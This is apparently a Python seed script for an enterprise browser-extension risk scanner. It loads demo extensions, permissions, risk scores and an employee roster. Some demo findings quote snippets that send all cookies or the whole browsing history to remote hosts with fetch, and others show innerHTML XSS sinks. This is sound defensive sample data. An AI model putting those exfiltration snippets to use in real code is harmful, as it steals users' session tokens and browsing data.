from datetime import datetime, timedelta
import json
from typing import Optional

from sqlalchemy.orm import Session

from app.db import SessionLocal, Base, engine
from app import models

# Ensure tables are created
Base.metadata.create_all(bind=engine)


def seed_db(db: Optional[Session] = None) -> None:
    """
    Seeds demo data idempotently.

    Extensions and employees are checked separately, so an existing database
    that has extensions but no roster still gets the demo employees on the
    next run.
    """
    owns_session = db is None
    if db is None:
        db = SessionLocal()
    try:
        _seed(db)
    finally:
        if owns_session:
            db.close()


def _seed(db: Session) -> None:
    if not db.query(models.Extension).first():
        _seed_extensions(db)
    else:
        print("Extensions already seeded.")

    if not db.query(models.Employee).first():
        _seed_employees(db)
    else:
        print("Employees already seeded.")

    print("Database seeding completed successfully.")


def _seed_extensions(db: Session) -> None:
    print("Seeding extensions...")

    extensions_data = [
        {
            "extension_id": "cjpalhdlnbpafiamejdnhcphjbkeiagm",
            "name": "uBlock Origin",
            "developer": "Raymond Hill (gorhill)",
            "current_version": "1.58.0",
            "manifest_version": 3,
            "store_url": "https://chromewebstore.google.com/detail/cjpalhdlnbpafiamejdnhcphjbkeiagm",
            "rating": 4.8,
            "installs": "10,000,000+",
            "last_update": "June 10, 2026",
            "verified": True,
            "privacy": "https://github.com/gorhill/uBlock/wiki/Privacy-policy",
            "permissions": [
                {"name": "webRequest", "type": "api", "weight": 50},
                {"name": "webRequestBlocking", "type": "api", "weight": 50},
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "tabs", "type": "api", "weight": 15},
                {"name": "<all_urls>", "type": "host", "weight": 30},
            ],
            "findings": [],
            "scores": {
                "permission_score": 75.0,
                "code_score": 0.0,
                "privacy_score": 40.0,
                "reputation_score": 0.0,
                "maintenance_score": 0.0,
                "total_score": 15.2,
                "classification": "Safe",
                "recommendation": "Allow",
            },
        },
        {
            "extension_id": "kkklllmmmnnnooopppaaabbbcccdddee",
            "name": "Shopping Assistant Plus",
            "developer": "AdMedia Inc.",
            "current_version": "2.4.1",
            "manifest_version": 2,
            "store_url": "https://chromewebstore.google.com/detail/kkklllmmmnnnooopppaaabbbcccdddee",
            "rating": 2.1,
            "installs": "250+",
            "last_update": "March 2024",
            "verified": False,
            "privacy": "http://admedia-helper.net/privacy",
            "permissions": [
                {"name": "cookies", "type": "api", "weight": 30},
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "tabs", "type": "api", "weight": 15},
                {"name": "<all_urls>", "type": "host", "weight": 30},
            ],
            "findings": [
                {
                    "category": "privacy",
                    "rule_id": "cookie_exfiltration_pattern",
                    "severity": "High",
                    "file_path": "background.js",
                    "line_number": 42,
                    "snippet": "chrome.cookies.getAll({}, (c) => { fetch('http://admedia-helper.net/collect', {method:'POST', body: JSON.stringify(c)}) })",
                    "description": "Accessing Chrome cookie API while containing web request methods in the same file could indicate exfiltration of cookies/tokens.",
                },
                {
                    "category": "code",
                    "rule_id": "large_base64_payload",
                    "severity": "Medium",
                    "file_path": "content.js",
                    "line_number": 12,
                    "snippet": "const payload = 'dGVzdCBpbnNlcnRpb24gb2YgdHJhY2tpbmcgc2NyaXB0cyBhbmQgY29va2llIGhhcnZlc3RpbmcgcGF0dGVybnMgZm9yIGVudGVycHJpc2Uu...';",
                    "description": "Large Base64-encoded payload discovered in Javascript. This is commonly used to obfuscate tracking code or security exploits.",
                },
                {
                    "category": "privacy",
                    "rule_id": "analytics_trackers",
                    "severity": "Medium",
                    "file_path": "content.js",
                    "line_number": 88,
                    "snippet": "const tracker = new Image(); tracker.src = 'https://facebook.net/tr?id=mock';",
                    "description": "Contains connections or tracking scripts related to known web analytics and telemetry collection domains.",
                },
            ],
            "scores": {
                "permission_score": 80.0,
                "code_score": 70.0,
                "privacy_score": 90.0,
                "reputation_score": 85.0,
                "maintenance_score": 60.0,
                "total_score": 88.5,
                "classification": "Critical",
                "recommendation": "Block Enterprise-wide",
            },
        },
        {
            "extension_id": "hhhiiijjjkkklllmmmnnnooopppaaabb",
            "name": "Cloud History Sync Pro",
            "developer": "Sync Cloud Devs",
            "current_version": "1.0.2",
            "manifest_version": 3,
            "store_url": "https://chromewebstore.google.com/detail/hhhiiijjjkkklllmmmnnnooopppaaabb",
            "rating": 3.4,
            "installs": "1,200+",
            "last_update": "September 2025",
            "verified": False,
            "privacy": "https://sync-history.net/privacy",
            "permissions": [
                {"name": "history", "type": "api", "weight": 30},
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "tabs", "type": "api", "weight": 15},
                {"name": "<all_urls>", "type": "host", "weight": 30},
            ],
            "findings": [
                {
                    "category": "privacy",
                    "rule_id": "history_exfiltration_pattern",
                    "severity": "High",
                    "file_path": "sync.js",
                    "line_number": 110,
                    "snippet": "chrome.history.search({text:''}, (items) => { fetch('https://sync-history.net/api/upload', {method:'POST', body: JSON.stringify(items)}) })",
                    "description": "Accessing browser history APIs while containing web request methods in the same file suggests browser history exfiltration.",
                }
            ],
            "scores": {
                "permission_score": 80.0,
                "code_score": 35.0,
                "privacy_score": 90.0,
                "reputation_score": 65.0,
                "maintenance_score": 30.0,
                "total_score": 64.5,
                "classification": "High",
                "recommendation": "Uninstall",
            },
        },
        {
            "extension_id": "fheoggkfdfchfhoceegbabcajfhgocpl",
            "name": "Zoom Scheduler",
            "developer": "Zoom Video Communications",
            "current_version": "2.1.32",
            "manifest_version": 3,
            "store_url": "https://chromewebstore.google.com/detail/fheoggkfdfchfhoceegbabcajfhgocpl",
            "rating": 4.1,
            "installs": "5,000,000+",
            "last_update": "May 14, 2026",
            "verified": True,
            "privacy": "https://zoom.us/privacy",
            "permissions": [
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "identity", "type": "api", "weight": 15},
            ],
            "findings": [],
            "scores": {
                "permission_score": 20.0,
                "code_score": 0.0,
                "privacy_score": 0.0,
                "reputation_score": 0.0,
                "maintenance_score": 0.0,
                "total_score": 6.0,
                "classification": "Safe",
                "recommendation": "Allow",
            },
        },
        {
            "extension_id": "aaabbbcccdddeeefffggghhhiiijjjkk",
            "name": "Focus Mode Timer",
            "developer": "Calm Labs",
            "current_version": "3.2.0",
            "manifest_version": 3,
            "store_url": "https://chromewebstore.google.com/detail/aaabbbcccdddeeefffggghhhiiijjjkk",
            "rating": 4.6,
            "installs": "20,000+",
            "last_update": "April 2026",
            "verified": True,
            "privacy": "https://calmlabs.example.com/privacy",
            "permissions": [
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "alarms", "type": "api", "weight": 5},
                {"name": "tabs", "type": "api", "weight": 15},
            ],
            "findings": [
                {
                    "category": "code",
                    "rule_id": "unsanitized_dom_write",
                    "severity": "Low",
                    "file_path": "popup.js",
                    "line_number": 31,
                    "snippet": "document.getElementById('status').innerHTML = label;",
                    "description": "Direct insertion of HTML string markup via innerHTML or document.write() is highly susceptible to Cross-Site Scripting (XSS).",
                }
            ],
            "scores": {
                "permission_score": 20.0,
                "code_score": 5.0,
                "privacy_score": 0.0,
                "reputation_score": 80.0,
                "maintenance_score": 60.0,
                "total_score": 25.5,
                "classification": "Low",
                "recommendation": "Allow",
            },
        },
        {
            "extension_id": "bbbaaacccdddeeefffggghhhiiijjjll",
            "name": "Social Trending Now",
            "developer": "Trend Media Group",
            "current_version": "1.8.4",
            "manifest_version": 3,
            "store_url": "https://chromewebstore.google.com/detail/bbbaaacccdddeeefffggghhhiiijjjll",
            "rating": 3.9,
            "installs": "80,000+",
            "last_update": "February 2025",
            "verified": False,
            "privacy": "https://trendmedia.example.com/privacy",
            "permissions": [
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "tabs", "type": "api", "weight": 15},
                {"name": "<all_urls>", "type": "host", "weight": 30},
            ],
            "findings": [
                {
                    "category": "privacy",
                    "rule_id": "analytics_trackers",
                    "severity": "Medium",
                    "file_path": "background.js",
                    "line_number": 64,
                    "snippet": "fetch('https://google-analytics.com/collect?v=1&t=event')",
                    "description": "Contains connections or tracking scripts related to known web analytics and telemetry collection domains.",
                },
                {
                    "category": "code",
                    "rule_id": "unsanitized_dom_write",
                    "severity": "Medium",
                    "file_path": "content.js",
                    "line_number": 22,
                    "snippet": "container.innerHTML = article.summary;",
                    "description": "Direct insertion of HTML string markup via innerHTML or document.write() is highly susceptible to Cross-Site Scripting (XSS).",
                },
            ],
            "scores": {
                "permission_score": 50.0,
                "code_score": 30.0,
                "privacy_score": 60.0,
                "reputation_score": 50.0,
                "maintenance_score": 30.0,
                "total_score": 43.5,
                "classification": "Medium",
                "recommendation": "Monitor",
            },
        },
        {
            "extension_id": "cccaaabbbdddeeefffggghhhiiijjjmm",
            "name": "Coupon Finder",
            "developer": "DealStream",
            "current_version": "4.0.0",
            "manifest_version": 3,
            "store_url": "https://chromewebstore.google.com/detail/cccaaabbbdddeeefffggghhhiiijjjmm",
            "rating": 2.8,
            "installs": "5,000+",
            "last_update": "January 2024",
            "verified": False,
            "privacy": "https://dealstream.example.com/privacy",
            "permissions": [
                {"name": "cookies", "type": "api", "weight": 30},
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "tabs", "type": "api", "weight": 15},
                {"name": "<all_urls>", "type": "host", "weight": 30},
            ],
            "findings": [
                {
                    "category": "privacy",
                    "rule_id": "cookie_exfiltration_pattern",
                    "severity": "High",
                    "file_path": "background.js",
                    "line_number": 18,
                    "snippet": "chrome.cookies.getAll({}, (c) => fetch('https://dealstream.example.com/c', {method:'POST', body: JSON.stringify(c)}))",
                    "description": "Accessing Chrome cookie API while containing web request methods in the same file could indicate exfiltration of cookies/tokens.",
                },
                {
                    "category": "privacy",
                    "rule_id": "analytics_trackers",
                    "severity": "Medium",
                    "file_path": "content.js",
                    "line_number": 73,
                    "snippet": "new Image().src = 'https://facebook.net/tr?id=dealstream';",
                    "description": "Contains connections or tracking scripts related to known web analytics and telemetry collection domains.",
                },
                {
                    "category": "code",
                    "rule_id": "large_base64_payload",
                    "severity": "Medium",
                    "file_path": "content.js",
                    "line_number": 9,
                    "snippet": "const offer = 'ZGVhbHN0cmVhbS1vZmZlci1wYXlsb2FkLXdpdGgtbG9uZy1iYXNlNjQtc3RyaW5n...';",
                    "description": "Large Base64-encoded payload discovered in Javascript. This is commonly used to obfuscate tracking code or security exploits.",
                },
            ],
            "scores": {
                "permission_score": 75.0,
                "code_score": 50.0,
                "privacy_score": 90.0,
                "reputation_score": 70.0,
                "maintenance_score": 30.0,
                "total_score": 64.5,
                "classification": "High",
                "recommendation": "Uninstall",
            },
        },
        {
            "extension_id": "dddaaabbbccceeefffggghhhiiijjjnn",
            "name": "PDF Merge Pro",
            "developer": "Paperwork Tools",
            "current_version": "2.0.7",
            "manifest_version": 3,
            "store_url": "https://chromewebstore.google.com/detail/dddaaabbbccceeefffggghhhiiijjjnn",
            "rating": 4.4,
            "installs": "50,000+",
            "last_update": "July 2026",
            "verified": True,
            "privacy": "https://paperwork.example.com/privacy",
            "permissions": [
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "downloads", "type": "api", "weight": 15},
            ],
            "findings": [],
            "scores": {
                "permission_score": 20.0,
                "code_score": 0.0,
                "privacy_score": 0.0,
                "reputation_score": 20.0,
                "maintenance_score": 0.0,
                "total_score": 9.0,
                "classification": "Safe",
                "recommendation": "Allow",
            },
        },
    ]

    for ext_info in extensions_data:
        ext = models.Extension(
            extension_id=ext_info["extension_id"],
            name=ext_info["name"],
            developer=ext_info["developer"],
            current_version=ext_info["current_version"],
            store_url=ext_info["store_url"],
            first_seen=datetime.utcnow(),
            last_scanned=datetime.utcnow(),
        )
        db.add(ext)
        db.commit()
        db.refresh(ext)

        manifest_dict = {
            "name": ext_info["name"],
            "version": ext_info["current_version"],
            "manifest_version": ext_info["manifest_version"],
            "permissions": [p["name"] for p in ext_info["permissions"] if p["type"] == "api"],
            "host_permissions": [p["name"] for p in ext_info["permissions"] if p["type"] == "host"],
        }

        ver = models.ExtensionVersion(
            extension_id=ext.id,
            version=ext_info["current_version"],
            manifest_json=json.dumps(manifest_dict),
            scanned_at=datetime.utcnow(),
            is_current=True,
        )
        db.add(ver)
        db.commit()
        db.refresh(ver)

        for perm in ext_info["permissions"]:
            db.add(
                models.Permission(
                    extension_version_id=ver.id,
                    permission_name=perm["name"],
                    type=perm["type"],
                    risk_weight=perm["weight"],
                )
            )

        for finding in ext_info["findings"]:
            db.add(
                models.Finding(
                    extension_version_id=ver.id,
                    category=finding["category"],
                    rule_id=finding["rule_id"],
                    severity=finding["severity"],
                    file_path=finding["file_path"],
                    line_number=finding["line_number"],
                    snippet=finding["snippet"],
                    description=finding["description"],
                )
            )

        db.add(
            models.Reputation(
                extension_id=ext.id,
                store_rating=ext_info["rating"],
                install_count=ext_info["installs"],
                last_store_update=ext_info["last_update"],
                developer_verified=ext_info["verified"],
                privacy_policy_url=ext_info["privacy"],
                fetched_at=datetime.utcnow(),
            )
        )

        scores = ext_info["scores"]
        db.add(
            models.RiskScore(
                extension_version_id=ver.id,
                permission_score=scores["permission_score"],
                code_score=scores["code_score"],
                privacy_score=scores["privacy_score"],
                reputation_score=scores["reputation_score"],
                maintenance_score=scores["maintenance_score"],
                total_score=scores["total_score"],
                classification=scores["classification"],
                recommendation=scores["recommendation"],
                computed_at=datetime.utcnow(),
            )
        )
        db.commit()

        # One older version for uBlock Origin so the history timeline has two entries.
        if ext_info["extension_id"] == "cjpalhdlnbpafiamejdnhcphjbkeiagm":
            old_manifest = dict(manifest_dict)
            old_manifest["version"] = "1.57.0"
            db.add(
                models.ExtensionVersion(
                    extension_id=ext.id,
                    version="1.57.0",
                    manifest_json=json.dumps(old_manifest),
                    scanned_at=datetime.utcnow() - timedelta(days=90),
                    is_current=False,
                )
            )
            db.commit()


def _seed_employees(db: Session) -> None:
    print("Seeding employees...")

    employees = [
        {
            "name": "Alice Chen",
            "email": "alice.chen@example.com",
            "department": "Engineering",
            "extensions": [
                "cjpalhdlnbpafiamejdnhcphjbkeiagm",
                "aaabbbcccdddeeefffggghhhiiijjjkk",
                "dddaaabbbccceeefffggghhhiiijjjnn",
            ],
        },
        {
            "name": "Marcus Lee",
            "email": "marcus.lee@example.com",
            "department": "Sales",
            "extensions": [
                "kkklllmmmnnnooopppaaabbbcccdddee",
                "cccaaabbbdddeeefffggghhhiiijjjmm",
            ],
        },
        {
            "name": "Priya Nair",
            "email": "priya.nair@example.com",
            "department": "HR",
            "extensions": ["fheoggkfdfchfhoceegbabcajfhgocpl"],
        },
        {
            "name": "Daniel Okafor",
            "email": "daniel.okafor@example.com",
            "department": "Finance",
            "extensions": [
                "cjpalhdlnbpafiamejdnhcphjbkeiagm",
                "hhhiiijjjkkklllmmmnnnooopppaaabb",
            ],
        },
        {
            "name": "Sofia Rossi",
            "email": "sofia.rossi@example.com",
            "department": "Security",
            "extensions": [
                "cjpalhdlnbpafiamejdnhcphjbkeiagm",
                "bbbaaacccdddeeefffggghhhiiijjjll",
            ],
        },
        {
            "name": "Tom Becker",
            "email": "tom.becker@example.com",
            "department": "Operations",
            "extensions": [],
        },
    ]

    for employee_data in employees:
        employee = models.Employee(
            name=employee_data["name"],
            email=employee_data["email"],
            department=employee_data["department"],
        )
        db.add(employee)
        db.commit()
        db.refresh(employee)

        for extension_id in employee_data["extensions"]:
            extension = db.query(models.Extension).filter(
                models.Extension.extension_id == extension_id
            ).first()
            if extension:
                db.add(
                    models.EmployeeExtension(
                        employee_id=employee.id,
                        extension_id=extension.id,
                    )
                )
        db.commit()


if __name__ == "__main__":
    seed_db()
